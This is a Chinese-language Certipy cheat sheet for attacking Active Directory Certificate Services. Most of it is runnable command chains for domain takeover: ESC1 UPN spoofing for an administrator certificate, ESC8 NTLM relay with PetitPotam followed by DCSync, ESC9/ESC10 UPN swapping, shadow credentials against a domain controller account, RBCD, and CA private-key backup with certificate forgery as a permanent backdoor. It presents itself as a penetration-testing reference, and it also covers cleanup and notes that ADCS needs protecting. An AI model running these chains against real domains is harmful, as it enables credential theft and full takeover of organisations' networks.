---
name: certipy
aliases: [certipy, cert]
tags: [AD, ADCS, 证书, ESC1, 域渗透]
summary: AD 证书服务（ADCS）攻击一把梭，ESC1-ESC16 全套
order: 10
---

## 帮助

### 全局参数（几乎所有子命令通用）

-u <user@domain>
  域账号，格式必须是 user@domain.local。

-p <password>
  明文密码。

-hashes <LM:NT>
  用哈希代替密码：-hashes :31d6cfe0d16ae931b73c59d7e0c089c0（LM 位留空即可）。

-dc-ip <IP>
  域控 IP。DNS 解析不到域内名字时必加，否则会卡在找 DC 上。

-target <地址>
  目标机器地址（CA 服务器、目标 DC 等），子命令不同含义略有差异。

-target-ip <IP>
  目标的 IP，-target 给域名时用它覆盖解析。

-ns <IP>
  指定 DNS 服务器。域内域名解析全靠它，比配 hosts 干净。

-dns-tcp
  DNS 查询走 TCP，绕过 UDP 53 被限的情况。

-timeout <秒>
  单次操作超时，默认 5。慢环境调到 15。

-debug
  打印详细调试信息。**排查失败先加它**，能看清是哪一步的报错。

-output <前缀>
  输出文件名前缀，默认用当前时间戳。

-json
  结果以 JSON 输出，方便二次处理。

-no-save
  不落盘 pfx/ccache，只要屏幕输出。

-vulnerable
  只显示可被利用的模板/CA。find 子命令的常用开关，报告里的精华。

-stdout
  直接把结果打到终端，不生成文件。

### 子命令一览

account
  创建 / 读 / 更新 / 删除机器账号。配合 RBCD 攻击用。

auth
  用 pfx 证书换 Kerberos 票据（TGT），这是 ADCS 攻击的收尾动作，落地为 ccache。

ca
  CA 级操作：查看、管理模板、备份还原。

cert
  证书管理：导出、转换、查询。

find
  侦察。枚举 CA、模板、权限，找出 ESC 系列漏洞。**永远是第一步。**

forge
  用 CA 私钥伪造任意证书，需要先拿到 CA 的 pfx。

ptt
  pass-the-ticket，把票据注入当前会话。

parse
  解析证书，看扩展字段（UPN、SID、DNS 名）。

relay
  把 NTLM 中继到 CA 的 HTTP 端点，直接申请证书（ESC8）。

req
  用模板申请证书。ESC1/ESC3/ESC15 都靠它。

shadow
  证书影子凭据（Shadow Credentials），改 msDS-KeyCredentialLink。

template
  模板级操作：改配置、恢复原配置、导出。

update
  Schannel 相关（老版本参数），新版已并入其他子命令。

### find：侦察

find
  `certipy find -u user@dom -p pass -dc-ip 10.0.0.1 -vulnerable -stdout`

  核心参数：

    默认会生成 .txt（人看）和 .json（BloodHound 导入）两份结果。加 -stdout 直接看，-old-bloodhound 兼容老版导入格式。

    -vulnerable 只列可利用的，报告时这个最关键。

    -enabled 只列已启用的模板和 CA。

    -hide-admins 隐藏内置管理员账号相关项，减少噪音。

    -stealth 隐蔽模式，少发几个查询（会漏东西，被监控时用）。

### req：申请证书

req
  `certipy req -u user@dom -p pass -ca CORP-CA -template User -dc-ip 10.0.0.1`

  关键参数：

    -ca <CA名>   CA 的 common name，find 结果里有。

    -template <模板>   要用的证书模板。

    -upn <UPN>   ESC1 的核心：申请时指定别人的 UPN，比如 -upn administrator@dom.local。

    -dns <域名>  指定 DNS 名，冒充服务用。

    -sid <SID>   指定 SID，配合 ESC9/ESC10 做权限提升。

    -subject <DN>  自定义主题，绕过某些检查。

    -pfx <文件>  已有证书时基于它续期（-renewal）。

    -on-behalf-of <用户>  申请代理证书（ESC3 场景）。

    -key-size <位数>  RSA 密钥长度，默认 2048。

    -application-policy <OID>  指定用途 OID，做 PKINIT 时可能需要。

    -archive-key  请求密钥归档，部分环境必需。

### auth：拿票据

auth
  `certipy auth -pfx admin.pfx -dc-ip 10.0.0.1`

  用证书走 PKINIT 认证，成功后拿到 TGT 的 ccache 和 NT 哈希。

  关键参数：

    -pfx <文件>  上一步 req 产出的证书。

    -domain <域>  pfx 里信息不全时手动指定。

    -username <用户>  同理。

    -dc-ip <IP>  指定要认证的 DC。

  **常见报错 `KDC_ERR_PADATA_TYPE_NOSUPP`**：说明 DC 没开 PKINIT（证书认证），这条路走不通，只能换思路。

### shadow：影子凭据

shadow auto
  `certipy shadow auto -u user@dom -p pass -account target_pc$ -dc-ip 10.0.0.1`

  一条龙：写 KeyCredential → 用证书认证拿票据 → 清理写回的值。

  其他动作：

    - shadow read    只读当前的 KeyCredential 信息
    - shadow add     手工添加一个设备凭据
    - shadow remove  删除指定凭据
    - shadow info    看目标对象的属性细节

  关键参数：-account <目标账号>（机器账号要带 $）、-device-id、-key-credential。

### relay：中继拿证书

relay
  `certipy relay -target ca.dom.local -ca CORP-CA -template DomainController`

  起一个 HTTP 中继服务，把受害机的 NTLM 认证转发到 CA 的 /certsrv，直接换到 DC 的证书（ESC8）。

  关键参数：

    -target <CA地址>  CA 的 HTTP 端点。
    -template <模板>  要申请的模板，做 DC 就填 DomainController。
    -altcert / -altdns  中继时替换证书里的字段。

  前提条件：CA 开了 HTTP 注册端点（默认就有），且目标能被强制认证（打印机、PetitPotam 之类）。

### ca / template：改配置

ca
  `certipy ca -u user@dom -p pass -ca CORP-CA -enable-template Shell`

  管理 CA 上的模板发布状态、查看 CA 信息、备份还原 CA 证书与私钥。

    -ca <CA名>        目标 CA
    -enable-template  把某个模板发布到 CA
    -disable-template 下线模板
    -backup           备份 CA 证书和私钥（拿到就能 forge）
    -restore          还原

template
  `certipy template -u user@dom -p pass -template ESC1 -save-old`

  改模板的 ACL/配置，把普通模板变成可利用模板。

    -save-old       先备份原配置，打完必须用 -restore 恢复，否则留痕且可能搞坏业务
    -restore        恢复备份
    -write-default-configuration  生成默认配置文件模板

### account / forge / ptt / parse

account create
  `certipy account create -u user@dom -p pass -user newpc -pass newpass -dns newpc.dom.local`

  创建机器账号（默认配额 10 时普通用户就能建），是 RBCD 攻击的前置。

account read / update / delete
  读、改、删账号属性。

account -user <名称>  目标账号名。

forge
  `certipy forge -ca-pfx ca.pfx -upn administrator@dom.local -subject "CN=Administrator"`

  有了 CA 私钥就能签任意证书，任何用户、任何 UPN。**这是 ADCS 攻击的终点**，等价于永久后门。

  -ca-pfx <文件>   CA 的 pfx（来自 ca -backup）。
  -upn / -dns / -sid / -subject  要伪造的身份字段。

ptt
  `certipy ptt -pfx admin.pfx`
  把证书对应的票据注入当前会话（Windows 上才有意义）。

parse
  `certipy parse -pfx admin.pfx`
  看证书里的 UPN、SID、DNS 字段，确认伪造是否生效。

## 示例

### 第一步：枚举出所有 ESC 漏洞

```bash
certipy find -u user@corp.local -p 'P@ssw0rd' -dc-ip 10.0.0.1 -vulnerable -stdout
```

输出里重点看 `[!] Vulnerabilities` 段落，ESC1/ESC8/ESC9 逐条列出来。同时生成的 json 可以直接丢进 BloodHound。

### ESC1：模板允许任意 UPN

```bash
certipy req -u user@corp.local -p 'P@ssw0rd' -ca CORP-CA -template VulnTemplate -upn administrator@corp.local -dc-ip 10.0.0.1
certipy auth -pfx administrator.pfx -dc-ip 10.0.0.1
```

模板允许"申请者在请求里指定主题"，且客户端身份可伪造，就能直接申请到管理员的证书。auth 成功后拿到 ccache，`export KRB5CCNAME=administrator.ccache` 即可用。

### ESC8：中继到 CA 拿 DC 证书

```bash
# 终端1：起中继
certipy relay -target http://ca.corp.local -ca CORP-CA -template DomainController

# 终端2：强制 DC 认证过来
python3 PetitPotam.py 10.0.0.100 10.0.0.1
```

拿到 DC 的 pfx 后用 `certipy auth -pfx dc.pfx` 换 TGT，再用 `secretsdump -k -no-pass` DCSync。

### ESC9/ESC10：弱证书映射提权

```bash
certipy account update -u user@corp.local -p pass -user victim -upn administrator@corp.local
certipy req -u victim@corp.local -p pass -ca CORP-CA -template User
certipy account update -u user@corp.local -p pass -user victim -upn victim@corp.local
certipy auth -pfx victim.pfx
```

先改受害者账号的 UPN，再以它身份申请证书，最后把 UPN 改回去。核心是 `StrongCertificateBindingEnforcement` 没开严格模式。

### 影子凭据打机器账号

```bash
certipy shadow auto -u user@corp.local -p pass -account DC01\$ -dc-ip 10.0.0.1
```

拿到 DC 机器账号的票据后直接 DCSync。比 ESC8 安静，前提是对目标对象有写权限。

### RBCD 组合拳

```bash
certipy account create -u user@corp.local -p pass -user FAKEPC -pass 'Fake123!' -dns FAKEPC.corp.local
certipy req -u 'FAKEPC$@corp.local' -p 'Fake123!' -ca CORP-CA -template Machine
certipy auth -pfx fakepc.pfx
```

新建机器账号 → 申请机器证书 → 拿票据 → 用 RBCD 配置委派，是拿到普通域用户后的常见提权链。

### 拿到 CA 后彻底控场

```bash
certipy ca -u admin@corp.local -p pass -ca CORP-CA -backup
certipy forge -ca-pfx CORP-CA.pfx -upn administrator@corp.local -subject "CN=Administrator"
certipy auth -pfx administrator_forged.pfx
```

CA 私钥一旦泄露，整个域就是永久失守 —— 改密码没用，得吊销并重建 CA。这也是为什么 ADCS 要被当作一级资产对待。

### 打完必须收尾

```bash
certipy template -u user@corp.local -p pass -template VulnTemplate -restore
```

改过模板配置的，一定用 -restore 恢复。留着不仅是不专业的痕迹，还可能让业务系统签不出证书。

## 笔记

### 版本差异是最大的坑

certipy 从 4.x 到 5.x 参数名改了不少（比如 `-username` 变 `-u`、`-dc-ip` 的行为调整）。**照着老博客的命令敲是必踩的坑。**

```bash
certipy -h
certipy req -h
```

先看版本的 help。本文按 4.8+ 的写法，遇到 "unrecognized arguments" 就查对应子命令的 help。

### KDC_ERR_PADATA_TYPE_NOSUPP

这是最让人抓狂的报错。原因：DC 没装或没启用证书认证（PKINIT）。常见于：

- 只有成员服务器装了 ADCS，DC 上没配证书模板
- DC 有证书但缺 `Smart Card Logon` / `Client Authentication` 用途

**判断方法**：`certipy find` 的输出里看 CA 是否有 DC 可用的模板。没有的话 ESC1 拿到的证书也没法认证，得换 ESC8 走中继。

### DNS 解析不通怎么办

域内名字解析失败时，certipy 会卡很久然后超时。三个解法，按顺序试：

1. `-dc-ip 10.0.0.1` 直接给 IP
2. `-ns 10.0.0.1` 指定域内 DNS
3. 临时改 `/etc/hosts` 或 `C:\Windows\System32\drivers\etc\hosts`

`-ns` 最干净，不用动系统配置，完事就走。

### 时钟同步

Kerberos 对时间敏感，偏差超过 5 分钟直接 `KRB_AP_ERR_SKEW`。

```bash
sudo ntpdate 10.0.0.1
```

或者 `rdate -n 10.0.0.1`。打域之前先把时间对齐，能省掉一半的诡异报错。

### pfx 文件要收好

`req` 产出的 `.pfx` 默认没有密码保护，里面是私钥 + 证书。这东西等价于账号凭据，**不要留在临时目录、不要进 git**。

用完要么删掉，要么挪到加密盘。同理，`certipy auth` 出来的 `.ccache` 也是可直接用的票据。

### 痕迹与合规

ADCS 攻击的痕迹比想象中多：

- 申请证书会在 CA 上留记录（事件日志、CA 数据库）
- 改模板配置会同步到所有 DC
- `certipy find` 的 LDAP 查询量不小，容易被 SIEM 抓

授权测试里做完必须：恢复模板配置、删掉新建的机器账号、清理写过的 msDS-KeyCredentialLink。交付报告里要写清楚做了哪些清理。
